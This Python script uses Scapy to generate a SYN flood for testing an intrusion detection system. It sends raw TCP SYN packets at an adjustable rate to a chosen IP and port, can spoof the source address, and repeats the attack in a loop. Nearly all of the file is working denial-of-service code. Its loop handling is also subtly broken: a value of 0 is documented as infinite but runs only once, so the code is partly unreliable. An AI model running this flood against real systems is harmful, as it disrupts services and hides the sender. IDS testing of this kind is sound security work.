"""
Attack Simulator - Generates SYN flood attack traffic for testing the IDS system.

This script sends raw SYN packets to simulate a realistic network attack pattern
that the IDS pipeline can detect and classify.
"""

import argparse
import time
from scapy.all import IP, TCP, send
import sys


def get_local_ip():
    """Get the local machine's IP address."""
    import socket
    try:
        # Create a dummy socket to get local IP
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def syn_flood_attack(
    target_ip="10.79.101.71",
    target_port=80,
    num_packets=100,
    rate=50,
    source_ip=None,
):
    """
    Simulate a SYN flood attack against a target IP and port.
    
    Args:
        target_ip (str): Target IP address to attack
        target_port (int): Target port number
        num_packets (int): Number of SYN packets to send
        rate (int): Packets per second
        source_ip (str): Source IP to spoof (if None, uses local IP)
    """
    if source_ip is None:
        source_ip = get_local_ip()
    
    print("\n" + "=" * 50)
    print("🚨 NETWORK ATTACK SIMULATOR 🚨")
    print("=" * 50)
    print(f"Attack Type    : SYN Flood")
    print(f"Target IP      : {target_ip}")
    print(f"Target Port    : {target_port}")
    print(f"Source IP      : {source_ip}")
    print(f"Packets        : {num_packets}")
    print(f"Rate           : {rate} packets/sec")
    print("=" * 50)
    print("\n⏳ Starting attack in 3 seconds...\n")
    time.sleep(3)
    
    print("Sending raw SYN packets using Scapy...")
    print("-" * 50)
    
    interval = 1.0 / rate  # Time between packets
    sent_count = 0
    start_time = time.time()
    
    try:
        for i in range(num_packets):
            # Create IP layer with spoofed source
            ip_layer = IP(src=source_ip, dst=target_ip)
            
            # Create TCP layer with SYN flag set
            tcp_layer = TCP(sport=12345 + i, dport=target_port, flags="S")
            
            # Combine and send packet (quiet mode)
            packet = ip_layer / tcp_layer
            send(packet, verbose=0)
            
            sent_count += 1
            
            # Progress update every 10 packets
            if sent_count % 10 == 0:
                elapsed = time.time() - start_time
                actual_rate = sent_count / elapsed if elapsed > 0 else 0
                print(f"✓ {sent_count:3d} packets sent  ({actual_rate:5.1f} packets/sec)")
            
            # Rate limiting
            time.sleep(interval)
        
        elapsed = time.time() - start_time
        print("-" * 50)
        print(f"\n✅ Attack Complete!")
        print(f"   Transmitted: {sent_count} packets")
        print(f"   Duration: {elapsed:.2f} seconds")
        print(f"   Average Rate: {sent_count/elapsed:.1f} packets/sec")
        print("\n💡 Check the IDS dashboard and alerts.log to see detections!")
        print("=" * 50 + "\n")
        
    except PermissionError:
        print("\n❌ ERROR: This script requires admin/root privileges!")
        print("   Windows: Right-click command prompt → 'Run as Administrator'")
        print("   Linux/Mac: Use 'sudo python attack_simulator.py'")
        sys.exit(1)
    except Exception as e:
        print(f"\n❌ Error sending packets: {e}")
        sys.exit(1)


def main():
    parser = argparse.ArgumentParser(
        description="Simulate a SYN flood network attack for IDS testing"
    )
    parser.add_argument(
        "--target-ip",
        default="10.79.101.71",
        help="Target IP address (default: 10.79.101.71)",
    )
    parser.add_argument(
        "--target-port",
        type=int,
        default=80,
        help="Target port (default: 80)",
    )
    parser.add_argument(
        "--num-packets",
        type=int,
        default=100,
        help="Number of SYN packets to send per attack (default: 100)",
    )
    parser.add_argument(
        "--rate",
        type=int,
        default=50,
        help="Packets per second (default: 50)",
    )
    parser.add_argument(
        "--source-ip",
        default=None,
        help="Source IP to spoof (default: local IP)",
    )
    parser.add_argument(
        "--loop",
        type=int,
        default=0,
        help="Number of times to repeat attack (0 = infinite, default: 0)",
    )
    parser.add_argument(
        "--interval",
        type=int,
        default=10,
        help="Seconds between attacks (default: 10)",
    )
    
    args = parser.parse_args()
    
    try:
        loop_count = 0
        while loop_count == 0 or (args.loop > 0 and loop_count < args.loop):
            syn_flood_attack(
                target_ip=args.target_ip,
                target_port=args.target_port,
                num_packets=args.num_packets,
                rate=args.rate,
                source_ip=args.source_ip,
            )
            loop_count += 1
            
            # If looping, wait before next attack
            if args.loop == 0 or loop_count < args.loop:
                print(f"\n⏳ Waiting {args.interval} seconds before next attack...")
                time.sleep(args.interval)
        
        print("\n✅ All attacks completed!")
    except KeyboardInterrupt:
        print("\n\n⚠️  Attack interrupted by user")
        sys.exit(0)


if __name__ == "__main__":
    main()
